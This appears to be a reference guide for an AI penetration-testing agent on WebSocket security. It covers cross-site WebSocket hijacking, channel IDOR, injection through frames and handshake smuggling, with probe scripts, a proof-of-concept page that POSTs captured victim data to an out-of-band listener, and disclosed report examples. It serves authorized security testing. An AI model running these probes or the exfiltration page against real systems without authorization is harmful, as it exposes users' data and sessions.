---
name: websocket
description: WebSocket and Socket.IO security — cross-site WebSocket hijacking, missing per-message authorization, injection through frames, subscription/channel IDOR and handshake smuggling
---

# WebSockets

WebSocket endpoints are often written outside the app's normal middleware: no
CSRF protection, no per-message authorization, no input validation. They carry
chat, notifications, live data, trading and admin consoles. Treat every message
type as an API endpoint.

## Attack surface

- Endpoints: `wss://target.com/ws`, `/socket`, `/cable` (Rails ActionCable), `/socket.io/?EIO=4&transport=websocket`, `/sockjs/`, `/hub` (SignalR), `/graphql` (subscriptions, `graphql-ws`/`graphql-transport-ws`), `/realtime` (Supabase), Firebase.
- Find them in JS bundles (`new WebSocket(`, `io(`, `HubConnectionBuilder`, `createClient({url:`), in the browser's network log, and with `list_requests` filtering on `Upgrade: websocket` / 101 responses.
- Message schemas: `{"type":"subscribe","channel":"user.123"}`, Socket.IO event arrays `42["event",{...}]`, ActionCable `{"command":"subscribe","identifier":"{\"channel\":\"...\"}"}`, GraphQL `{"type":"subscribe","payload":{"query":"subscription{...}"}}`.

## Detection — probe and signal

Capture a working session first: browse the feature with the browser tools and
read frames (the DevTools `devtools` tool exposes WebSocket frames; the proxy
records the handshake). Replay with a client in the sandbox:

```bash
# handshake check with your cookie and a foreign Origin: 101 means accepted
curl -si --http1.1 -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  -H 'Cookie: session=A_SESSION' -H 'Origin: https://attacker.tld' https://target.com/ws | head -5
# full client (`websockets` is installed)
python3 - <<'E'
import asyncio, websockets, json
async def m():
    async with websockets.connect("wss://target.com/ws",
        additional_headers={"Cookie":"session=A_SESSION","Origin":"https://attacker.tld"}) as ws:
        await ws.send(json.dumps({"type":"subscribe","channel":"user.VICTIM_ID"}))
        print(await ws.recv())
asyncio.run(m())
E
```

| Probe | Vulnerable signal |
|---|---|
| Handshake with `Origin: https://attacker.tld` and the victim's cookie | `101 Switching Protocols` and data flows — **CSWSH** (cookie-authenticated socket with no Origin check) |
| Handshake with no cookie / no token | 101 and messages returned — unauthenticated socket |
| Subscribe to another user's/org's channel id, room, or topic | their events arrive — channel IDOR |
| Send an action message (update, delete, admin command) as a low-privilege user | executed — authorization only enforced in the HTTP API, not on the socket |
| Token in the URL (`?token=`) | logged by proxies, leaks via Referer — and test if an expired/other user's token works |
| Socket-auth once, then change role/log out | socket keeps old privileges — no re-check after handshake |
| Inject into message fields: XSS payloads rendered by other clients, SQL/NoSQL/command payloads into server-side handlers | stored XSS in other users' UIs; SQL errors/time delays (`sqlmap` can't speak WS directly — wrap with a tiny HTTP-to-WS relay script) |
| GraphQL over WS: introspection and queries via the socket when HTTP blocks them | introspection or auth-less queries work over WS |
| Oversized/many frames, compression bombs | only with permission — DoS is usually out of scope |
| Handshake smuggling: reverse proxy that upgrades on a failed/forged `Upgrade` and then tunnels raw HTTP | internal endpoints reachable through the "socket" (see `http_request_smuggling`) |

## CSWSH PoC

```html
<script>
const ws = new WebSocket("wss://target.com/ws");
ws.onopen = () => ws.send(JSON.stringify({type:"get_profile"}));
ws.onmessage = e => { document.body.innerText += e.data + "\n";
  fetch("https://cswsh.<id>.oast.fun/c", {method:"POST", body:e.data}); };
</script>
```

Serve it from `/workspace/pocs/` (`python3 -m http.server 8088 -d /workspace/pocs`)
and open `http://127.0.0.1:8088/cswsh.html` in the browser tool while logged in
as the victim account; the page and the interactsh log both show the data.

Works only when the session cookie is sent cross-site: `SameSite=None`, or the
attacker page is same-site (a subdomain). Check `Set-Cookie` before claiming.

Variants: `search_payload_reference(query="cross-site websocket hijacking", topic="websocket")`.

## Real-world patterns

`search_disclosed_reports(query="websocket")`:

- Grammarly #535436 — no Origin check, cross-site WebSocket hijacking.
- Uber #201326 — Mattermost WebSocket without Origin check exposed internal chat.
- Shopify #1023669 — staff without permissions listened to conversations by subscribing to WebSocket events.
- Stripo #915541 — CSWSH used to steal the XSRF token.
- Nuri #862835 — GraphQL introspection through an unauthenticated WebSocket.
- Mattermost #2541027 — posts sent over WebSockets not sanitized.

## Proof standard

- CSWSH: hosted PoC page opened in the browser tool while logged in as your victim account; your listener receives that account's data or the action is performed on it. Include the handshake response headers (no Origin rejection) and the cookie `SameSite`.
- Authorization: two accounts; frames from A that read or modify B's data, with B's id in the response.
- Injection: show the payload frame and the server-side effect or the rendered payload in another account's client.

## Anti-patterns

- "No Origin check" on a socket authenticated by a token the attacker page can't obtain (header/first-message token from JS memory) — not CSWSH.
- Reporting public broadcast channels (prices, public chat) as data exposure.
- Load/DoS testing sockets without explicit permission.
- Leaving long-lived sockets or subscriptions running against production after the test.
